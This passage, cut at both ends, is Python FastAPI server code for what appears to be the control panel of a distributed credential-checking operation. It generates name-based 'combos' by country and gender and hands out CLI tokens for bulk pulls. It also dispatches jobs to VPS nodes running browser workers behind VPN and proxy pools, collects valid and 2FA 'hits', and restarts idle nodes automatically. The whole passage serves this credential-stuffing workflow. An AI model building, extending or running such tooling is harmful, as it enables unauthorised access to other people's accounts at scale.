        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="File not found")

        def _read() -> dict:
            size = os.path.getsize(fp)
            with open(fp, "rb") as f:
                head = f.read(limit)
            return {
                "ok": True,
                "filename": fname,
                "size": size,
                "truncated": size > limit,
                "editable": size <= limit,
                "content": head.decode("utf-8", errors="replace"),
            }

        return await asyncio.to_thread(_read)

    @app.get("/api/v1/files/server/{filename}/download")
    async def download_server_file(filename: str, user: dict = Depends(require_ui_auth)):
        fname, fp = _safe_files_subdir_path("files", filename, owner_user=_tenant_of(user))
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="File not found")
        return FileResponse(fp, media_type="text/plain; charset=utf-8", filename=fname)

    @app.post("/api/v1/gen", status_code=202)
    async def enqueue_gen_job(body: GenRequestBody, user: dict = Depends(require_ui_auth)):
        try:
            if body.vps_labels is not None:
                jobs = gen_mgr.enqueue_batch(
                    _tenant_of(user),
                    vps_labels=body.vps_labels,
                    count=body.count,
                    countries=body.countries,
                    gender=body.gender,
                    is_owner=_is_owner(user),
                )
                return {"ok": True, "jobs": jobs, "job": jobs[0], "queued": len(jobs)}
            job = gen_mgr.enqueue(
                _tenant_of(user),
                vps_label=body.vps_label,
                count=body.count,
                countries=body.countries,
                gender=body.gender,
                is_owner=_is_owner(user),
            )
        except GenQueueLimitError as gle:
            raise HTTPException(status_code=429, detail=str(gle)) from gle
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve)) from ve
        return {"ok": True, "job": job}

    async def _get_seen_total_fast() -> int:
        from induk import gen_service as _gs
        abs_p = os.path.abspath(gen_mgr.seen_db_path)
        now_m = time.monotonic()
        with _gs._SEEN_COUNT_LOCK:
            cached = _gs._SEEN_COUNT_CACHE.get(abs_p)
            if cached is not None and (now_m - cached[1]) < _gs._SEEN_COUNT_TTL_S and os.path.exists(abs_p):
                return cached[0]
        return await asyncio.to_thread(count_seen_db, gen_mgr.seen_db_path)

    @app.get("/api/v1/gen/jobs")
    async def list_gen_jobs(user: dict = Depends(require_ui_auth)):
        jobs = gen_mgr.list_jobs(owner_user=_list_scope_owner(user))
        seen_total = await _get_seen_total_fast()
        return {"jobs": jobs, "seen_total": seen_total}

    @app.get("/api/v1/gen/jobs/{job_id}")
    async def get_gen_job(job_id: str, user: dict = Depends(require_ui_auth)):
        job = gen_mgr.get_job(job_id)
        if job is None:
            raise HTTPException(status_code=404, detail="Gen job not found")
        if not _is_owner(user) and str(job.get("owner_user") or "") != _tenant_of(user):
            raise HTTPException(status_code=403, detail="Forbidden")
        return {"job": job}

    _GEN_COUNTRY_RE = re.compile(r"^[A-Za-z]{2,8}\Z")
    _GEN_LABEL_RE = re.compile(r"^[A-Za-z0-9._ -]{1,40}\Z")

    @app.get("/api/v1/gen/tokens", dependencies=[Depends(require_owner_auth)])
    async def list_gen_cli_tokens():
        rows = await db.list_gen_cli_tokens()
        return {"ok": True, "tokens": rows}

    @app.post("/api/v1/gen/tokens", status_code=201)
    async def create_gen_cli_token(body: GenCliTokenCreateBody, user: dict = Depends(require_owner_auth)):
        lbl = body.label.strip()
        if not _GEN_LABEL_RE.fullmatch(lbl):
            raise HTTPException(status_code=400, detail="Label must contain 1-40 alphanumeric/._- characters")
        rec = await db.create_gen_cli_token(
            lbl,
            owner_user=str(user.get("username") or resolved_user),
            max_count=body.max_count,
            expires_days=body.expires_days,
        )
        return {"ok": True, "token": rec}

    @app.delete("/api/v1/gen/tokens/{token_id}", dependencies=[Depends(require_owner_auth)])
    async def revoke_gen_cli_token(token_id: str):
        tid = _validate_safe_id(token_id, "token_id")
        revoked = await db.revoke_gen_cli_token(tid)
        if not revoked:
            raise HTTPException(status_code=404, detail="Gen token not found or already revoked")
        return {"ok": True, "token_id": tid}

    @app.get("/api/v1/gen/cli/status")
    async def gen_cli_status(tok: dict = Depends(require_gen_cli_auth)):
        seen_total = await _get_seen_total_fast()
        return {
            "ok": True,
            "seen_total": seen_total,
            "label": tok["label"],
            "max_count": int(tok["max_count"]),
            "expires_at": float(tok.get("expires_at") or 0.0),
        }

    @app.post("/api/v1/gen/cli/pull")
    async def gen_cli_pull(body: GenCliPullBody, request: Request, tok: dict = Depends(require_gen_cli_auth)):
        ip = _client_ip(request)
        rate_k = f"{tok['token_id']}:{ip}"
        gen_pull_limiter.check(rate_k)
        gen_pull_req_limiter.check(rate_k)
        max_allowed = min(50000, max(100, int(tok.get("max_count") or 50000)))
        if body.count > max_allowed:
            gen_pull_limiter.record_fail(rate_k)
            raise HTTPException(status_code=400, detail=f"Requested count {body.count} exceeds token limit {max_allowed}")
        clean_gender = (body.gender or "all").strip().lower()
        if clean_gender not in ("all", "male", "female"):
            gen_pull_limiter.record_fail(rate_k)
            raise HTTPException(status_code=400, detail="gender must be 'all', 'male', or 'female'")
        clean_countries: list[str] | None = None
        if body.countries:
            clean_countries = []
            for cc in body.countries:
                cs = str(cc or "").strip().upper()
                if not _GEN_COUNTRY_RE.fullmatch(cs):
                    gen_pull_limiter.record_fail(rate_k)
                    raise HTTPException(status_code=400, detail=f"Invalid country code: {cs!r}")
                if cs not in clean_countries:
                    clean_countries.append(cs)
        gen_pull_req_limiter.record_fail(rate_k)
        try:
            rows = await asyncio.to_thread(
                generate_combos,
                int(body.count),
                db_path=gen_mgr.names_db_path,
                seen_db=gen_mgr.seen_db_path,
                countries=clean_countries,
                gender=clean_gender,
            )
        except ValueError as ve:
            gen_pull_limiter.record_fail(rate_k)
            raise HTTPException(status_code=400, detail=str(ve)) from ve
        tid = str(tok.get("token_id") or "")
        if tid.startswith("gt_"):
            await db.record_gen_cli_usage(tid, len(rows))
        seen_total = await _get_seen_total_fast()
        return {
            "ok": True,
            "count": len(rows),
            "seen_total": seen_total,
            "combos": rows,
        }

    _auto_idle_last_trigger_ts: list[float] = [0.0]

    async def _compute_remaining_combo_for_vps(vid: str, node_owner: str, job_id: str = "") -> dict:
        req_jid = _validate_safe_id(job_id, "job_id") if job_id.strip() else ""
        jobs = await db.list_jobs(limit=100, owner_user=node_owner)
        jobs_dir = _tenant_subdir(node_owner, "jobs")
        target_jid = ""
        if req_jid:
            if os.path.isfile(os.path.join(jobs_dir, req_jid, f"{vid}.txt")):
                target_jid = req_jid
        else:
            for j in jobs:
                cand_jid = str(j.get("job_id") or "")
                assigned = j.get("vps_ids") or []
                has_txt = bool(cand_jid and os.path.isfile(os.path.join(jobs_dir, cand_jid, f"{vid}.txt")))
                if has_txt:
                    target_jid = cand_jid
                    break
                if vid in assigned:
                    return {
                        "ok": False,
                        "status_code": 404,
                        "detail": f"Latest job for {vid} ({cand_jid}) uses {j.get('mode') or 'local'} mode without an Induk combo file",
                    }
        if not target_jid:
            return {"ok": False, "status_code": 404, "detail": f"No uploaded job combo found for {vid}"}

        valid_rows = [r for r in await db.export_hits(target_jid, hit_type="VALID", dedup="none") if r.get("vps_id") == vid]
        otp_rows = [r for r in await db.export_hits(target_jid, hit_type="OTP", dedup="none") if r.get("vps_id") == vid]

        ozip = os.path.join(jobs_dir, target_jid, "outputs", f"{vid}.zip")
        done_marker = os.path.join(jobs_dir, target_jid, "outputs", f"{vid}.done")
        async with _get_job_lock(target_jid):
            def _read_inputs() -> tuple[str, bytes | None, bool]:
                with open(os.path.join(jobs_dir, target_jid, f"{vid}.txt"), "r", encoding="utf-8", errors="ignore") as fh:
                    c_raw = fh.read()
                z_raw = open(ozip, "rb").read() if os.path.isfile(ozip) else None
                return c_raw, z_raw, os.path.isfile(done_marker)

            combo_raw, zip_raw, has_done = await asyncio.to_thread(_read_inputs)

        def _compute() -> dict:
            done_texts: dict[str, str] = {}
            if zip_raw is not None:
                parsed = _validate_and_read_output_zip(zip_raw, entry_checker=_is_allowed_output_entry)
                for rel, txt in parsed.items():
                    if rel in ("hit_valid.txt", "hit_2fa.txt", "invalid.txt", ".done_valid.txt"):
                        done_texts[rel] = txt
            if valid_rows:
                db_v = "\n".join(str(r.get("raw_line") or "") for r in valid_rows if r.get("raw_line"))
                done_texts["hit_valid.txt"] = (done_texts.get("hit_valid.txt", "") + "\n" + db_v).strip()
            if otp_rows:
                db_o = "\n".join(str(r.get("raw_line") or "") for r in otp_rows if r.get("raw_line"))
                done_texts["hit_2fa.txt"] = (done_texts.get("hit_2fa.txt", "") + "\n" + db_o).strip()

            done_keys = extract_done_keys_from_texts(done_texts)
            all_lines, remaining = filter_remaining_combos(combo_raw, done_keys)
            return {
                "ok": True,
                "vps_id": vid,
                "job_id": target_jid,
                "filename": f"remaining_{vid}.txt",
                "total": len(all_lines),
                "checked_known": len(all_lines) - len(remaining),
                "remaining_count": len(remaining),
                "combo_text": ("\n".join(remaining) + "\n") if remaining else "",
                "has_done": has_done,
            }

        try:
            return await asyncio.to_thread(_compute)
        except Exception as exc:
            return {"ok": False, "status_code": 500, "detail": f"Failed to read output {target_jid}/{vid}: {exc}"}

    async def _auto_idle_gen_and_start(
        vid: str,
        n_owner: str,
        last_start: dict | None,
        count: int,
        default_workers: int,
        default_tabs: int,
        default_browsers: int,
        start_delay_s: float = 0.0,
    ) -> None:
        try:
            if start_delay_s > 0.0:
                await asyncio.sleep(float(start_delay_s))
                if app_closing[0] or vid not in hub.agent_sockets or vid in manual_stopped_vids:
                    return
            if vid not in hub.agent_sockets or vid in manual_stopped_vids:
                return
            nodes_now, _ = await _list_nodes_live()
            node_now = next((x for x in nodes_now if str(x.get("vps_id") or "") == vid), None)
            if node_now is None or str(node_now.get("effective_state") or "").upper() != "IDLE":
                return

            tel_now = node_now.get("telemetry") or {}
            tel_jid = str(tel_now.get("job_id") or node_now.get("job_id") or "")
            prog = tel_now.get("progress") or {}
            prog_jid = str(prog.get("job_id") or tel_jid or "")
            prog_total = int(prog.get("total") or 0)
            prog_checked = int(prog.get("checked") or 0)
            prog_status = str(prog.get("status") or "").upper()

            rem = await _compute_remaining_combo_for_vps(vid, n_owner)
            if not rem.get("ok") and int(rem.get("status_code") or 0) >= 500:
                auto_idle_cooldown[vid] = time.time() + 120.0
                LOG.warning("Auto-idle remaining-combo check failed for %s: %s", vid, rem.get("detail"))
                return

            resumed = False
            resume_jid = ""
            combo_text = ""
            fname = ""
            out_override = ""
            dispatch_count = count

            if rem.get("ok"):
                cand_jid = str(rem.get("job_id") or "")
                rem_cnt = int(rem.get("remaining_count") or 0)
                job_completed = (
                    prog_jid == cand_jid
                    and prog_total > 0
                    and prog_checked >= prog_total
                    and prog_status != "VPN_LEASE_LOST"
                )
                has_evidence = (
                    (prog_jid == cand_jid)
                    or (not tel_jid and bool(prog))
                    or (int(rem.get("checked_known") or 0) > 0 and not bool(rem.get("has_done")))
                )
                if (
                    cand_jid
                    and not cand_jid.startswith(("rc_", "recheck_"))
                    and rem_cnt > 0
                    and not job_completed
                    and has_evidence
                ):
                    resumed = True
                    resume_jid = cand_jid
                    combo_text = str(rem.get("combo_text") or "")
                    fname = f"rem_{vid}.txt"
                    ls_jid = str((last_start or {}).get("job_id") or "")
                    ls_out = str((last_start or {}).get("output_name") or "").strip() if ls_jid == cand_jid else ""
                    out_override = ls_out or cand_jid
                    dispatch_count = rem_cnt

            if not resumed:
                safe_lbl = re.sub(r"[^A-Za-z0-9_-]+", "_", vid)[:32].strip("_-") or "vps"
                try:
                    job = gen_mgr.enqueue(n_owner, vps_label=safe_lbl, count=count, is_owner=True)
                except Exception as exc:
                    auto_idle_cooldown[vid] = time.time() + 120.0
                    LOG.warning("Auto-idle gen enqueue failed for %s: %s", vid, exc)
                    return
                jid = str(job.get("job_id") or "")
                await hub.broadcast_ui({"type": "gen_updated"}, owner_user=n_owner, include_owner=True)

                deadline = time.monotonic() + 300.0
                cur_job: dict | None = None
                while time.monotonic() < deadline and not app_closing[0]:
                    cur_job = gen_mgr.get_job(jid)
                    if cur_job and str(cur_job.get("status") or "") in ("done", "failed"):
                        break
                    await asyncio.sleep(0.5)
                if not cur_job or str(cur_job.get("status") or "") != "done" or not cur_job.get("filename"):
                    auto_idle_cooldown[vid] = time.time() + 120.0
                    LOG.warning("Auto-idle gen failed/timed out for %s (job=%s)", vid, jid)
                    return

                if vid not in hub.agent_sockets or vid in manual_stopped_vids:
                    return
                nodes_now, _ = await _list_nodes_live()
                node_now = next((x for x in nodes_now if str(x.get("vps_id") or "") == vid), None)
                if node_now is None or str(node_now.get("effective_state") or "").upper() != "IDLE":
                    return

                fname = str(cur_job["filename"])
                fpath = os.path.join(_tenant_subdir(n_owner, "files"), fname)
                if not os.path.isfile(fpath):
                    auto_idle_cooldown[vid] = time.time() + 120.0
                    return
                combo_text = await asyncio.to_thread(lambda: open(fpath, "r", encoding="utf-8", errors="ignore").read())
                if not combo_text.strip():
                    auto_idle_cooldown[vid] = time.time() + 120.0
                    return
                dispatch_count = int(cur_job.get("generated") or count)

            eff_args, eff_workers, eff_tabs, eff_browsers = _normalize_checker_sizing_args(
                (last_start or {}).get("args"),
                workers=default_workers,
                tabs=default_tabs,
                browsers=default_browsers,
            )
            disp = await _dispatch_job_internal(
                JobDispatchBody(
                    vps_ids=[vid],
                    mode="split",
                    combo_text=combo_text,
                    filename=fname,
                    output_name_override=out_override,
                    args=eff_args,
                    workers="auto",
                    two_tab=None,
                    distribute_vpn=False,
                ),
                owner_user=n_owner,
                user=None,
            )
            now_d = time.time()
            auto_idle_cooldown[vid] = now_d + 120.0
            gen_label = f"resume:{resume_jid}" if resumed else fname
            auto_idle_recent.append({
                "vps_id": vid,
                "job_id": disp["job_id"],
                "gen_file": gen_label,
                "resumed": resumed,
                "count": dispatch_count,
                "workers": eff_workers,
                "tabs": eff_tabs,
                "browsers": eff_browsers,
                "args": eff_args,
                "at": round(now_d, 1),
            })
            if len(auto_idle_recent) > 20:
                del auto_idle_recent[:-20]
            LOG.info(
                "Auto-idle %s %s with %s (%d combos, %dw/%dt/%db, args=%s)",
                "resumed" if resumed else "started",
                vid,
                gen_label,
                dispatch_count,
                eff_workers,
                eff_tabs,
                eff_browsers,
                eff_args,
            )
            await hub.broadcast_ui({"type": "auto_idle_updated", "vps_id": vid}, owner_user=n_owner, include_owner=True)
            if not resumed:
                await hub.broadcast_ui({"type": "gen_updated"}, owner_user=n_owner, include_owner=True)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            auto_idle_cooldown[vid] = time.time() + 120.0
            LOG.warning("Auto-idle worker error for %s: %s", vid, exc)
        finally:
            auto_idle_in_flight.discard(vid)
            idle_since.pop(vid, None)

    async def _auto_idle_tick_once() -> list[str]:
        nodes, _ = await _list_nodes_live()
        now = time.time()
        live_ids: set[str] = set()
        for n in nodes:
            vid = str(n.get("vps_id") or "")
            if not vid:
                continue
            live_ids.add(vid)
            eff_st = str(n.get("effective_state") or "OFFLINE").upper()
            if eff_st in ("RUNNING", "ROTATING", "STARTING"):
                idle_since.pop(vid, None)
                stopped_at = manual_stopped_at.get(vid)
                if stopped_at is None or (time.monotonic() - stopped_at) >= 45.0:
                    manual_stopped_vids.discard(vid)
                    manual_stopped_at.pop(vid, None)
            elif eff_st == "IDLE" and vid in hub.agent_sockets:
                idle_since.setdefault(vid, now)
            else:
                idle_since.pop(vid, None)
        for stale_v in [k for k in list(idle_since) if k not in live_ids]:
            idle_since.pop(stale_v, None)

        if not bool(auto_idle_cfg.get("enabled")):
            return []
        pool_ai = _resolve_gw_pool()
        async with broker_lock:
            hyb_cfg_on = bool(hybrid_cfg.get("enabled"))
            hyb_ready = bool(hyb_cfg_on and hybrid_cfg.get("proxies") and not _hybrid_quota_exceeded_locked())
        if pool_ai or hyb_cfg_on:
            vpn_free = 0
            if pool_ai:
                _gw_ok_ai, _gmax_ai, _gact_ai, vpn_free = await _refresh_gw_cap(pool_ai, timeout_s=3.0)
            if vpn_free <= 0 and not hyb_ready:
                return []
        override_d = getattr(app.state, "auto_idle_delay_override_s", None)
        delay_s = float(override_d) if override_d is not None else max(60.0, float(auto_idle_cfg.get("idle_minutes") or 5) * 60.0)
        stagger_override = getattr(app.state, "auto_idle_stagger_s", None)
        stagger_s = float(stagger_override) if stagger_override is not None else (12.0 if auto_idle_poll_s > 0 else 0.0)
        skip_win = bool(auto_idle_cfg.get("skip_windows", True))
        gen_cnt = max(1000, min(200000, int(auto_idle_cfg.get("count") or 50000)))
        def_workers = max(1, min(30, int(auto_idle_cfg.get("default_workers") or 3)))
        def_tabs = max(1, min(6, int(auto_idle_cfg.get("default_tabs") or 1)))
        def_browsers = max(0, min(8, int(auto_idle_cfg.get("default_browsers") if auto_idle_cfg.get("default_browsers") is not None else 3)))
        base_wait = (
            max(0.0, (_auto_idle_last_trigger_ts[0] + stagger_s) - now)
            if (stagger_s > 0.0 and _auto_idle_last_trigger_ts[0] > 0.0)
            else 0.0
        )
        triggered: list[str] = []

        for n in nodes:
            if len(triggered) >= 2:
                break
            vid = str(n.get("vps_id") or "")
            if not vid or vid not in hub.agent_sockets:
                continue
            if str(n.get("effective_state") or "").upper() != "IDLE":
                continue
            if vid in manual_stopped_vids or vid in auto_idle_in_flight:
                continue
            if now < float(auto_idle_cooldown.get(vid) or 0.0):
                continue
            if (prov_jobs.get(vid) or {}).get("status") == "running":
                continue
            if skip_win and "win" in str(n.get("os_info") or "").lower():
                continue
            if (now - float(idle_since.get(vid) or now)) < delay_s:
                continue
            last_start = await db.get_last_start_payload(vid)
            n_owner = str(n.get("owner_user") or resolved_user)
            auto_idle_in_flight.add(vid)
            node_delay = base_wait + stagger_s * len(triggered)
            t = asyncio.create_task(
                _auto_idle_gen_and_start(
                    vid, n_owner, last_start or {}, gen_cnt, def_workers, def_tabs, def_browsers, start_delay_s=node_delay
                )
            )
            ssh_tasks.add(t)
            t.add_done_callback(ssh_tasks.discard)
            triggered.append(vid)
        if triggered and stagger_s > 0.0:
            _auto_idle_last_trigger_ts[0] = now + base_wait + stagger_s * (len(triggered) - 1)
        return triggered

    app.state.run_auto_idle_tick = _auto_idle_tick_once
    app.state.auto_idle_idle_since = idle_since
    app.state.auto_idle_manual_stopped = manual_stopped_vids
    app.state.auto_idle_manual_stopped_at = manual_stopped_at
    app.state.active_broker_leases = active_broker_leases
    app.state.vpn_free_state = _vpn_free_since
    app.state.gw_cap_cache = _gw_cap_cache
    app.state.hybrid_cfg = hybrid_cfg

    @app.get("/api/v1/auto-idle", dependencies=[Depends(require_owner_auth)])
    async def get_auto_idle_status():
        now = time.time()
        seen_total = await _get_seen_total_fast()
        return {
            "ok": True,
            "config": dict(auto_idle_cfg),
            "seen_total": seen_total,
            "idle_tracking": {vid: round(max(0.0, now - ts), 1) for vid, ts in sorted(idle_since.items())},
            "in_flight": sorted(auto_idle_in_flight),
            "manual_stopped": sorted(manual_stopped_vids),
            "recent": list(reversed(auto_idle_recent)),
        }

    @app.post("/api/v1/auto-idle", dependencies=[Depends(require_owner_auth)])
    async def set_auto_idle_config(body: AutoIdleConfigBody):
        auto_idle_cfg["enabled"] = bool(body.enabled)
        auto_idle_cfg["idle_minutes"] = int(body.idle_minutes)
        auto_idle_cfg["count"] = int(body.count)
        auto_idle_cfg["default_workers"] = int(body.default_workers)
        auto_idle_cfg["default_tabs"] = int(body.default_tabs)
        auto_idle_cfg["default_browsers"] = int(body.default_browsers)
        auto_idle_cfg["skip_windows"] = bool(body.skip_windows)
        _save_auto_idle_cfg()
        await hub.broadcast_ui({"type": "auto_idle_updated"}, owner_user=resolved_user, include_owner=True)
        return {"ok": True, "config": dict(auto_idle_cfg)}

    @app.post("/api/v1/files/server/rename")
    async def rename_server_file(body: FileRenameBody, user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        old_n, old_p = _safe_files_subdir_path("files", body.old_name, owner_user=eff_owner)
        new_n, new_p = _safe_files_subdir_path("files", body.new_name, allow_add_ext=True, owner_user=eff_owner)
        if not os.path.isfile(old_p):
            raise HTTPException(status_code=404, detail=f"Not found: {old_n}")
        if os.path.exists(new_p):
            raise HTTPException(status_code=409, detail=f"Already exists: {new_n}")
        await asyncio.to_thread(os.replace, old_p, new_p)
        return {"ok": True, "old_name": old_n, "new_name": new_n}

    @app.delete("/api/v1/files/server/{filename}")
    async def delete_server_file(filename: str, user: dict = Depends(require_ui_auth)):
        fname, fp = _safe_files_subdir_path("files", filename, owner_user=_tenant_of(user))
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="File not found")
        await asyncio.to_thread(os.remove, fp)
        return {"ok": True, "filename": fname}

    @app.post("/api/v1/files/server/push")
    async def push_server_file_to_vps(body: ServerFilePushBody, user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        fname, fp = _safe_files_subdir_path("files", body.filename, owner_user=eff_owner)
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="Server file not found")
        dst_name = _safe_txt_filename(body.target_name.strip() or fname, allow_add_ext=True)
        dedup_ids = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in body.vps_ids))
        if not dedup_ids:
            raise HTTPException(status_code=400, detail="No VPS selected")
        await _assert_vps_access(user, dedup_ids)
        queued = [
            await _push_command_to_node(
                vid,
                "PUT_FILE",
                {"scope": "input", "path": dst_name, "file_url": f"/api/v1/agent/files/{fname}", "overwrite": body.overwrite},
            )
            for vid in dedup_ids
        ]
        return {"ok": True, "filename": fname, "target_name": dst_name, "queued": queued}

    @app.post("/api/v1/files/server/run")
    async def run_server_file(body: ServerFileRunBody, user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        fname, fp = _safe_files_subdir_path("files", body.filename, owner_user=eff_owner)
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="Server file not found")
        combo_text = await asyncio.to_thread(lambda: open(fp, "r", encoding="utf-8", errors="ignore").read())
        return await _dispatch_job_internal(
            JobDispatchBody(
                vps_ids=body.vps_ids,
                mode="split",
                split_strategy=body.split_strategy,
                combo_text=combo_text,
                args=body.args,
                workers=body.workers,
                two_tab=body.two_tab,
                filename=fname,
                distribute_vpn=body.distribute_vpn,
                vpn_folders=body.vpn_folders,
            ),
            owner_user=eff_owner,
            user=user,
        )

    @app.get("/api/v1/files/vps/input")
    async def list_vps_input_files(vps_id: str = Query(default=""), user: dict = Depends(require_ui_auth)):
        nodes, _ = await _list_nodes_live(owner_user=_list_scope_owner(user))
        if vps_id.strip():
            vid = _validate_safe_id(vps_id, "vps_id")
            await _assert_vps_access(user, [vid])
            nodes = [n for n in nodes if n["vps_id"] == vid]
        out = []
        for n in nodes:
            tel = n.get("telemetry") or {}
            files = []
            for ent in tel.get("local_inputs") or []:
                p = str(ent.get("path") or "")
                files.append({
                    "name": p[len("input/") :] if p.startswith("input/") else p,
                    "path": p,
                    "size": int(ent.get("size") or 0),
                    "mtime": int(ent.get("mtime") or 0),
                })
            out.append({"vps_id": n["vps_id"], "state": n.get("effective_state"), "files": files})
        return {"nodes": out}

    @app.post("/api/v1/files/vps/input/upload")
    async def upload_file_to_vps_input(
        vps_ids: str = Form(...),
        filename: str = Form(default=""),
        save_to_server: bool = Form(default=False),
        file: UploadFile = File(...),
        user: dict = Depends(require_ui_auth),
    ):
        eff_owner = _tenant_of(user)
        raw = await _read_upload_limited(file)
        clean_ids = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in vps_ids.split(",") if v.strip()))
        if not clean_ids:
            raise HTTPException(status_code=400, detail="No VPS selected")
        await _assert_vps_access(user, clean_ids)
        await asyncio.to_thread(_cleanup_old_staged, 86400.0, eff_owner)
        if not _is_owner(user):
            await asyncio.to_thread(_enforce_tenant_quota, eff_owner, len(raw))
        clean_fn = filename.strip()
        target_name = _safe_txt_filename(
            clean_fn or (file.filename or "upload.txt").strip() or "upload.txt",
            allow_add_ext=bool(clean_fn),
            sanitize_upload=not bool(clean_fn),
        )
        if save_to_server:
            _, sfp = _safe_files_subdir_path("files", target_name, owner_user=eff_owner)
            await asyncio.to_thread(_write_bytes_atomic, sfp, raw)
            furl = f"/api/v1/agent/files/{target_name}"
        else:
            staged_name = _make_staged_name(target_name)
            _, sfp = _safe_files_subdir_path("staged_uploads", staged_name, owner_user=eff_owner)
            await asyncio.to_thread(_write_bytes_atomic, sfp, raw)
            furl = f"/api/v1/agent/staged/{staged_name}"
        queued = [
            await _push_command_to_node(vid, "PUT_FILE", {"scope": "input", "path": target_name, "file_url": furl, "overwrite": True})
            for vid in clean_ids
        ]
        return {"ok": True, "filename": target_name, "size": len(raw), "queued": queued}

    @app.get("/api/v1/files/vps/file")
    async def fetch_vps_file(
        vps_id: str = Query(...),
        scope: str = Query(default="input"),
        path: str = Query(...),
        download: bool = Query(default=False),
        limit: int = Query(default=524288, ge=1024, le=2097152),
        user: dict = Depends(require_ui_auth),
    ):
        vid = _validate_safe_id(vps_id, "vps_id")
        await _assert_vps_access(user, [vid])
        if scope not in ("input", "output"):
            raise HTTPException(status_code=422, detail="scope must be input or output")
        if scope == "input":
            clean_path = _safe_txt_filename(path[len("input/") :] if path.startswith("input/") else path)
        else:
            norm = path.replace("\\", "/").strip("/")
            if "/" not in norm or ".." in norm or not _is_allowed_output_entry(norm.split("/", 1)[1]) or not _VPS_ID_PAT.match(norm.split("/", 1)[0]):
                raise HTTPException(status_code=422, detail="Invalid output file path")
            clean_path = norm
        if vid not in hub.agent_sockets:
            raise HTTPException(status_code=503, detail=f"VPS {vid} WebSocket is offline")
        req_id = secrets.token_urlsafe(16)
        fut: asyncio.Future = asyncio.get_running_loop().create_future()
        pending_file_rpcs[req_id] = (vid, fut)
        try:
            pushed = await hub.push_to_agent(
                vid,
                {
                    "type": "fetch_file",
                    "req_id": req_id,
                    "scope": scope,
                    "path": clean_path,
                    "upload_url": f"/api/v1/agent/file-rpc/{req_id}",
                    "max_bytes": 20 * 1024 * 1024,
                },
            )
            if not pushed:
                raise HTTPException(status_code=503, detail=f"VPS {vid} WebSocket send failed")
            raw = await asyncio.wait_for(fut, timeout=30.0)
        except HTTPException:
            raise
        except asyncio.TimeoutError as exc:
            raise HTTPException(status_code=504, detail=f"Timed out fetching file from {vid}") from exc
        except FileNotFoundError as exc:
            raise HTTPException(status_code=404, detail=str(exc)) from exc
        except Exception as exc:
            raise HTTPException(status_code=502, detail=str(exc)) from exc
        finally:
            pending_file_rpcs.pop(req_id, None)
        bn = os.path.basename(clean_path)
        if download:
            return Response(
                raw,
                media_type="text/plain; charset=utf-8",
                headers={"Content-Disposition": f'attachment; filename="{bn}"'},
            )
        return {
            "ok": True,
            "vps_id": vid,
            "scope": scope,
            "path": clean_path,
            "filename": bn,
            "size": len(raw),
            "truncated": len(raw) > limit,
            "editable": len(raw) <= limit and scope == "input",
            "content": raw[:limit].decode("utf-8", errors="replace"),
        }

    @app.post("/api/v1/files/vps/input/save")
    async def save_vps_input_file(body: ServerFileSaveBody, vps_id: str = Query(...), user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        vid = _validate_safe_id(vps_id, "vps_id")
        await _assert_vps_access(user, [vid])
        fname = _safe_txt_filename(body.filename, allow_add_ext=True)
        raw = (body.content or "").encode("utf-8")
        if len(raw) > 100 * 1024 * 1024:
            raise HTTPException(status_code=413, detail="Content exceeds 100MB limit")
        await asyncio.to_thread(_cleanup_old_staged, 86400.0, eff_owner)
        staged_name = _make_staged_name(fname)
        _, sfp = _safe_files_subdir_path("staged_uploads", staged_name, owner_user=eff_owner)
        await asyncio.to_thread(_write_bytes_atomic, sfp, raw)
        cmd = await _push_command_to_node(
            vid,
            "PUT_FILE",
            {"scope": "input", "path": fname, "file_url": f"/api/v1/agent/staged/{staged_name}", "overwrite": body.overwrite},
        )
        return {"ok": True, "filename": fname, "command": cmd}

    @app.post("/api/v1/files/vps/rename")
    async def rename_vps_input_file(body: VpsFileRenameBody, user: dict = Depends(require_ui_auth)):
        vid = _validate_safe_id(body.vps_id, "vps_id")
        await _assert_vps_access(user, [vid])
        src = _safe_txt_filename(body.src[len("input/") :] if body.src.startswith("input/") else body.src)
        dst = _safe_txt_filename(body.dst, allow_add_ext=True)
        cmd = await _push_command_to_node(vid, "RENAME_FILE", {"scope": "input", "src": src, "dst": dst})
        return {"ok": True, "command": cmd}

    @app.delete("/api/v1/files/vps")
    async def delete_vps_file(vps_id: str = Query(...), scope: str = Query(default="input"), path: str = Query(...), user: dict = Depends(require_ui_auth)):
        vid = _validate_safe_id(vps_id, "vps_id")
        await _assert_vps_access(user, [vid])
        if scope == "input":
            clean_p = _safe_txt_filename(path[len("input/") :] if path.startswith("input/") else path)
        elif scope == "output":
            norm = path.replace("\\", "/").strip("/")
            parts = norm.split("/")
            if not _VPS_ID_PAT.match(parts[0]) or ".." in norm or ".." in parts:
                raise HTTPException(status_code=422, detail="Invalid output path")
            if len(parts) > 1 and not _is_allowed_output_entry("/".join(parts[1:])):
                raise HTTPException(status_code=422, detail="Invalid output file")
            clean_p = norm
        else:
            raise HTTPException(status_code=422, detail="scope must be input or output")
        cmd = await _push_command_to_node(vid, "DELETE_FILE", {"scope": scope, "path": clean_p})
        return {"ok": True, "command": cmd}

    @app.get("/api/v1/files/outputs")
    async def list_output_files(user: dict = Depends(require_ui_auth)):
        _, folders, folder_lines, folder_cards = await _collect_merged_outputs(None, owner_user=_list_scope_owner(user))
        items = []
        for fd in folders:
            fl = folder_lines.get(fd) or {}
            fc = folder_cards.get(fd) or {}
            f_entries = []
            for rel, lines in sorted(fl.items()):
                body = ("\n".join(lines) + "\n").encode("utf-8")
                f_entries.append({"name": rel, "kind": "lines", "count": len(lines), "bytes": len(body)})
            for rel, cards in sorted(fc.items()):
                body = (f"\n\n{_CARD_SEP}\n\n".join(cards) + f"\n\n{_CARD_SEP}\n").encode("utf-8")
                f_entries.append({"name": rel, "kind": "cards", "count": len(cards), "bytes": len(body)})
            items.append({
                "folder": fd,
                "valid": len(fl.get("hit_valid.txt") or []),
